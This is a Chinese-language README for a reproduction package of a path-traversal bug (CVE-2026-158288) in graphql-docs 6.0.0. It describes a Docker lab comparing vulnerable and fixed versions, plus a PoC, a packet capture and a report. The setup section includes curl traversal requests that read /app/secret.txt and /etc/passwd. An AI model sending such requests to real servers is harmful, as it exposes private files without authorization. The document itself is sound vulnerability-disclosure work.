# graphql-docs 6.0.0 —— 复现镜像 + CVE-2026-158288 复现交付

本目录是交付根目录。包含一个基于 RubyGems 真实上游 `graphql-docs` 6.0.0（`role=repro`）的最小可复现
环境（`GraphQLDocs::App` Rack 应用，rackup + puma），与一条漏洞复现三件套（PoC / PCAP / 报告）：

- `CVE-2026-158288`（CWE-22 路径遍历，CVSS 3.1 **7.5 HIGH**）：`GraphQLDocs::App#serve_asset`
  （`lib/graphql-docs/app.rb` v6.0.0 L258-L271）把 `PATH_INFO` 里 `/assets/` 之后的残余直接拼进
  `File.join(<gem>/lib/graphql-docs/layouts/assets, asset_path)` 并用 `File.exist?`/`File.read` 返回。
  `File.join` 不归一 `..`，Rack 服务器（本镜像用 Puma）原样透传路径，未认证攻击者请求
  `/assets/../../...` 即可读取 `layouts/assets` 目录之外的任意 Rack 进程可读文件（实测读到
  `/app/secret.txt`、`/etc/passwd`、`lib/graphql-docs/layouts/default.html`）。
  受影响：graphql-docs < 6.0.1；修复 commit
  `73723690f0e6d9678c2bd698194e4a57f90e00b7`（`File.realpath` + 前缀校验，越界一律 404）。
- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-158288.md`
- PoC：`poc/cve-2026-158288.py`
- 证据：`evidence/CVE-2026-158288.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/CVE-2026-158288-nvd-candidates.md`（NVD/CVE.org 扩展检索：命中 5 / 候选 4 / 已选 0，
  全部因 `av-not-network` 或 `other-product` 跳过；通道 `api+cveorg`，NVD 网页通道无结果降级到 API）
- 镜像 tar：`graphql-docs_6.0.0.tar`（校验以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158288 | PASS | 90 | evidence/CVE-2026-158288.pcap | poc/cve-2026-158288.py | REPORT-CVE-2026-158288.md | graphql-docs 6.0.0 GraphQLDocs::App#serve_asset 对 /assets/../../../../../../../../app/secret.txt 与 /etc/passwd 返回 200 并读出内容（GQLDOCS-TRAVERSAL-SECRET-158288、root:x:0:0:），正常资产 200、不存在资产 404；6.0.1 修复版对同一遍历请求返回 404 Asset not found、正常资产仍 200 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum graphql-docs_6.0.0.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i graphql-docs_6.0.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'graphql-docs:6.0.0$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `graphql-docs:6.0.0` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（一键启动的复现环境）

- 基础镜像 ruby 3.2（经本机镜像加速器 `docker.1ms.run` 拉取）。
- 真实上游 gem：`gem install graphql-docs -v 6.0.0`（装到 `/opt/gems`，含 graphql / commonmarker /
  escape_utils / sass-embedded / html-pipeline 等依赖）；另有 `graphql-docs -v 6.0.1`
  （装到 `/opt/gems601`，`--ignore-dependencies`，共用 6.0.0 的依赖）作为修复版对照；
  服务器栈 `rackup` + `puma` + `webrick`。镜像内实测 Ruby 3.2.11、graphql-docs 6.0.0 / 6.0.1。
- `/app/config.ru`：按 `GQLDOCS_VERSION` 激活精确版本（`gem "graphql-docs", "= 6.0.0"`），
  以 `/app/schema.graphql` 构造 `GraphQLDocs::App.new(schema:, options: {base_url: "", use_default_styles: true, cache: true})`
  并 `run app`（与 gem README「Standalone Rack App」一致）。
- `/app/start.sh`：同一个 config.ru 起两个 `rackup -s puma` 实例：

  | 容器端口 | graphql-docs 版本 | 用途 |
  |---|---|---|
  | 9292 | 6.0.0 | 漏洞版（`/assets/../..` 路径遍历可越权读文件） |
  | 9293 | 6.0.1 | 修复版对照（同一遍历请求返回 404 `Asset not found`） |

- `/app/secret.txt`：`layouts/assets` 目录之外的靶文件（内容以 `GQLDOCS-TRAVERSAL-SECRET-158288`
  开头），用于证明能读到布局目录之外的文件；`/etc/passwd` 则证明可读任意进程可读文件。
- 镜像 `EXPOSE 9292 9293`，`CMD ["/app/start.sh"]`，无认证、无凭据。
- 构建材料（`Dockerfile`、`app/config.ru`、`app/schema.graphql`、`app/secret.txt`、`app/start.sh`）
  不在交付目录，已归档到兄弟目录 `graphql-docs_6.0.0_build/docker/`（可重跑构建）。

## 启动与访问

镜像不需要额外配置或环境变量，默认即监听 `0.0.0.0:9292`（6.0.0）与 `0.0.0.0:9293`（6.0.1）：

```bash
docker run -d --name gqldocs158288 \
  -p 127.0.0.1:19292:9292 -p 127.0.0.1:19293:9293 "$IMG"

# 正常文档页与资产
curl --noproxy '*' -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:19292/
curl --noproxy '*' -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:19292/assets/images/menu.png

# 路径遍历（curl 需要 --path-as-is，否则客户端自己会归一 ..）
curl --noproxy '*' -sS --path-as-is 'http://127.0.0.1:19292/assets/../../../../../../../../app/secret.txt'
curl --noproxy '*' -sS --path-as-is -o /dev/null -w '%{http_code}\n' \
     'http://127.0.0.1:19293/assets/../../../../../../../../app/secret.txt'   # 6.0.1 修复版: 404

# PoC（6.0.1 对照端口默认取 6.0.0 端口 +1；可用 GQLDOCS_FIXED_TARGET 覆盖）
python3 poc/cve-2026-158288.py --target http://127.0.0.1:19292

# 一键复现 + 抓包 + nonce 绑定 + 回写 MANIFEST（需插件 kit，示例）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-158288.py --target http://127.0.0.1:19292 \
   --cve CVE-2026-158288 --capture-filter "tcp port 19292 or tcp port 19293" --iface lo \
   --force --update-manifest
```

运行后清理：`docker rm -f gqldocs158288`。

> 安全提示：镜像里的两个 Rack 服务都**没有任何认证**，会按请求读取任意可读文件。只应绑定
> `127.0.0.1`（如上面 `-p 127.0.0.1:<宿主端口>:9292`）用于本机复现，**严禁暴露到公网或不可信网络**
> （`-P` 会发布到宿主所有接口）。

## 复现结论摘要

- 6.0.0（Puma 直连，未认证）：`/assets/../../../../../../../../app/secret.txt` → 200 且读到
  `GQLDOCS-TRAVERSAL-SECRET-158288`；`/assets/../../../../../../../../../../etc/passwd` → 200 且读到
  `root:x:0:0:root:/root:/bin/bash`；`/assets/../default.html` → 200 读到 `layouts/default.html`
  （ERB 模板原文）。正常资产 `/assets/images/menu.png` → 200 image/png，不存在的资产 → 404。
- 6.0.1（修复版，端口 9293）：同一 T1/T2 遍历请求 → 404 `Asset not found`，正常资产仍 200。
- 证据绑定：`evidence/CVE-2026-158288.pcap` 90 帧（`lo`），sha256 `ff670178f0e437242dd6e07a269c6e155ab1d01db31f4df3569b77c2bba89bb6`，
  原始字节含本次 nonce `RV-64eee86326773615a18d11a8`（`MANIFEST.json` 的 `nonce`）。
- 边界：只验证了 Puma 直连；若前置 Rack 服务器/反向代理对路径做 `..` 归一化，该漏洞可能不可达
  （详见报告 §7）。
- 关键词扩展：命中 5 / 候选 4 / **已选 0**，未扩张复现任何候选（详见 `docs/` 候选文档）。
